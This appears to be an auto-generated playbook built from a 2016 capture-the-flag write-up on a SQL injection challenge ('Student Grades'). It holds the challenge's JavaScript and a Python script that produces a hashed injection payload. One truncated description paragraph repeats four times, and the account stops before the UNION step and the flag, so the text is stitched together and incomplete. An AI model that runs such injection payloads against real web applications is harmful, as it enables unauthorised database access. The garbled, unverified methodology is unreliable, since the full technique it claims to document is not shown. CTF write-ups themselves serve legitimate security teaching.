# Student Grades (Web, 50pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D78FA875C47760F1`
> Repository: bl4de/ctf
> Original path: 2016/TUCTF_2016/Student_Grades_Web50/README.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/TUCTF_2016/Student_Grades_Web50/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016
**Difficulty:** 

## Description

We can see web application to check some user grades: When username is entered and 'Check my grades' pressed, little JavaScript code is executed sending AJAX request after some additional data manipulation: After quick investigation of response, there's SQL query in the comment: There's obvious SQL Injection flaw in this query (no data sanitization, used LIKE '%' and so on). I've created simple script to generate payloads and prepare them using formula find in JavaScript code above: First payload finds number of columns: Second payload execute UNION based SQL Injection: Next grabs table(s) and column(s): Result: Let's try table _tuctf_junk_: Result: Nope. No flag in this table. Next, _tuctf_

## Concept

We can see web application to check some user grades: When username is entered and 'Check my grades' pressed, little JavaScript code is executed sending AJAX request after some additional data manipulation: After quick investigation of response, there's SQL query in the comment: There's obvious SQL Injection flaw in this query (no data sanitization, used LIKE '%' and so on). I've created simple script to generate payloads and prepare them using formula find in JavaScript code above: First payload finds number of columns: Second payload execute UNION based SQL Injection: Next grabs table(s) and column(s): Result: Let's try table _tuctf_junk_: Result: Nope. No flag in this table. Next, _tuctf_

## Objective

Reproduce the documented solution for Student Grades (Web, 50pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python

## Phases

### exploitation: Solution

We can see web application to check some user grades: When username is entered and 'Check my grades' pressed, little JavaScript code is executed sending AJAX request after some additional data manipulation: After quick investigation of response, there's SQL query in the comment: There's obvious SQL Injection flaw in this query (no data sanitization, used LIKE '%' and so on). I've created simple script to generate payloads and prepare them using formula find in JavaScript code above: First payloa

```javascript
document.getElementById('submit').addEventListener('click',
                        function(event){
                          event.preventDefault();
                          var input = document.getElementById('info');
                          //var query = 'SELECT * from Names where name=\'' + input.value + '\'';
                          var inp_str = input.value;
                          inp_str = inp_str.replace(/\W+/g, " ");
                          var md5_str = md5(inp_str);
                          var send_str = inp_str+' '+md5_str;
                          var post_data = {name: send_str, submit:1};
                          $.ajax({
                              type: "POST",
                              url: "/postQuery.php",
                              data: post_data,
                              success: function(data){document.getElementById('results').innerHTML=data;}
                          });
                        }
                      );
```

### exploitation: Solution (command 2)

We can see web application to check some user grades: When username is entered and 'Check my grades' pressed, little JavaScript code is executed sending AJAX request after some additional data manipulation: After quick investigation of response, there's SQL query in the comment: There's obvious SQL Injection flaw in this query (no data sanitization, used LIKE '%' and so on). I've created simple script to generate payloads and prepare them using formula find in JavaScript code above: First payloa

```python
#!/usr/bin/python
import hashlib

p = "boby' or '1'='1' order by 2,'"

h = hashlib.md5(p)
print "\n\n" + p + "+" + h.hexdigest()
```

### exploitation: Solution (command 3)

We can see web application to check some user grades: When username is entered and 'Check my grades' pressed, little JavaScript code is executed sending AJAX request after some additional data manipulation: After quick investigation of response, there's SQL query in the comment: There's obvious SQL Injection flaw in this query (no data sanitization, used LIKE '%' and so on). I've created simple script to generate payloads and prepare them using formula find in JavaScript code above: First payloa

Documented artifact:
p = "boby' or '1'='1' order by 2,'"

## Source

- Repository: `bl4de/ctf`
- Path: `2016/TUCTF_2016/Student_Grades_Web50/README.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2016/TUCTF_2016/Student_Grades_Web50/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
